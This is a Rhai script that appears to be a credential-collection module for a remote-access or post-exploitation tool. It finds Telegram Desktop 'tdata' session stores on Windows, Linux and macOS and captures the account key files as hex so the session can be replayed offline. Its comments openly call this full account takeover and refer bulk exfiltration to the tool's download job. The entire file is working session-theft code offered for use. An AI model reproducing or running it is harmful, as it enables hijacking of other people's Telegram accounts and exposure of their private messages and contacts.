// cred_telegram.rhai - Telegram Desktop session (tdata) collector.
//
// BLUF: locates the Telegram Desktop "tdata" directory for the current
// user and returns its structure as one JSON document. tdata holds the
// account key files; a full copy of it is account takeover (messages,
// contacts, channels). This collector maps the store and pulls the small
// key files (hex) so the session can be replayed offline; bulk tree
// exfil stays on the standard download / streaming-ZIP path.
//
// Coverage:
// - Windows: %APPDATA%\Telegram Desktop\tdata (desktop and UWP build)
// - Linux: ~/.local/share/TelegramDesktop, flatpak and snap installs
// - macOS: ~/Library/Application Support/Telegram Desktop
//
// Files above 256 KiB are listed with size but not captured. Missing
// directories are reported as absent, never as errors.
//
// Note: walk loops live at script top level on purpose - the Rhai engine
// allows deeper expressions there than inside fn bodies.
//
// Usage:
// cred_telegram -> resolve the home directory from the environment
// cred_telegram <home> -> explicit home directory (tests, mounted images)
//
// Output: one JSON document on stdout (lands in the Jobs panel / history).

let max_cap_bytes = 262144;      // 256 KiB per captured file
let max_cap_files = 32;          // captured files per tdata tree
let max_list = 128;              // listed entries per tdata tree
let max_depth = 3;               // walk depth inside tdata

fn esc(s) {
    // String.replace mutates in place and returns () in this rhai build.
    s.replace("\\", "\\\\");
    s.replace("\"", "\\\"");
    s.replace("\n", "\\n");
    s.replace("\r", "\\r");
    s.replace("\t", "\\t");
    return s;
}

fn env_or(name, fallback) {
    let v = internal_env(name);
    if v == "Not Found" || v == "" { return fallback; }
    return v;
}

// Directory listing as a Rhai array of [name, is_dir, size]. Empty on error.
fn ls_entries(dir) {
    let out = [];
    let listing = internal_ls(dir);
    if listing.starts_with("Error") { return out; }
    if internal_json_get(listing, "error") != "null" { return out; }
    let i = 0;
    loop {
        let name = internal_json_get(listing, i + ".name");
        if name == "null" { break; }
        let is_dir = internal_json_get(listing, i + ".is_dir") == "true";
        let size = parse_int(internal_json_get(listing, i + ".size"));
        out.push([name, is_dir, size]);
        i += 1;
        if i >= 2000 { break; }
    }
    return out;
}

// Interesting tdata members: key files and the per-account map files
// (16-hex-char account dirs, files inside carry the same prefix).
// Cache, media and emoji content is noise for takeover.
fn interesting(name) {
    let ln = name.to_lower();
    if ln == "key_datas" || ln == "key_data" { return true; }
    return ln.starts_with("d877f783d5d3ef8c");
}

// ── Platform layout ────────────────────────────────────────────────────
let is_windows = internal_env("OS") == "Windows_NT";
let is_mac = !is_windows && internal_exists("/System/Library/CoreServices") == "true";
let sep = if is_windows { "\\" } else { "/" };
let platform = if is_windows { "windows" } else if is_mac { "macos" } else { "linux" };

let home = if args.len() > 0 { args[0] } else {
    env_or(if is_windows { "USERPROFILE" } else { "HOME" }, "")
};
if home == "" { return "cred_telegram: could not determine a home directory"; }

let roaming = if is_windows { env_or("APPDATA", home + sep + "AppData" + sep + "Roaming") }
    else if is_mac { home + sep + "Library" + sep + "Application Support" }
    else { env_or("XDG_CONFIG_HOME", home + sep + ".config") };

// Candidate tdata locations per platform.
let roots = [];
if is_windows {
    roots.push(roaming + sep + "Telegram Desktop" + sep + "tdata");
    roots.push(roaming + sep + "Telegram Desktop UWP" + sep + "tdata");
} else if is_mac {
    roots.push(roaming + sep + "Telegram Desktop" + sep + "tdata");
} else {
    roots.push(home + sep + ".local" + sep + "share" + sep + "TelegramDesktop" + sep + "tdata");
    roots.push(home + sep + ".var" + sep + "app" + sep + "org.telegram.desktop" + sep +
               "data" + sep + "TelegramDesktop" + sep + "tdata");
    roots.push(home + sep + "snap" + sep + "telegram-desktop" + sep + "current" + sep +
               ".local" + sep + "share" + sep + "TelegramDesktop" + sep + "tdata");
}

print_log("cred_telegram: probing " + roots.len() + " tdata location(s) (" + platform + ")");

let installs = "[";
let found = 0;
let captured_total = 0;
for root in roots {
    if internal_exists(root) != "true" {
        if installs != "[" { installs += ","; }
        installs += "{\"present\":false,\"path\":\"" + esc(root) + "\"}";
        continue;
    }
    found += 1;

    // Bounded walk of the tdata tree (top level; see header note).
    let files_json = "[";
    let cap_json = "[";
    let files = 0;
    let bytes = 0;
    let captured = 0;
    let stack = [[root, 0]];
    while stack.len() > 0 {
        let item = stack.pop();
        let d = item[0];
        let depth = item[1];
        let depth_next = depth + 1;
        let keep_walking = files < max_list;
        for e in ls_entries(d) {
            let ename = e[0];
            let eisdir = e[1];
            let esize = e[2];
            let full = d + sep + ename;
            if eisdir {
                if depth < max_depth && keep_walking { stack.push([full, depth_next]); }
                continue;
            }
            files += 1;
            bytes += esize;
            if files <= max_list {
                if files_json != "[" { files_json += ","; }
                files_json += "{\"path\":\"" + esc(full) + "\",\"size\":" + esize + "}";
            }
            // Capture small key material only.
            if captured < max_cap_files && esize > 0 && esize <= max_cap_bytes && interesting(ename) {
                let hex = internal_read_bytes(full);
                if !hex.starts_with("Error:") {
                    captured += 1;
                    if cap_json != "[" { cap_json += ","; }
                    cap_json += "{\"path\":\"" + esc(full) + "\",\"size\":" + esize +
                                ",\"encoding\":\"hex\",\"data\":\"" + hex + "\"}";
                }
            }
        }
    }
    files_json += "]";
    cap_json += "]";
    captured_total += captured;
    if installs != "[" { installs += ","; }
    installs += "{\"present\":true,\"path\":\"" + esc(root) + "\",\"files\":" + files +
                ",\"bytes\":" + bytes + ",\"captured_files\":" + captured +
                ",\"listing\":" + files_json + ",\"captured\":" + cap_json + "}";
}
installs += "]";

print_log("cred_telegram: " + found + " tdata install(s), " + captured_total + " key file(s) captured");
return "{\"source\":\"telegram\",\"platform\":\"" + platform + "\",\"home\":\"" + esc(home) +
       "\",\"installs_present\":" + found +
       ",\"note\":\"tdata equals full account takeover; bulk tree exfil uses the download job\"" +
       ",\"installs\":" + installs + "}";
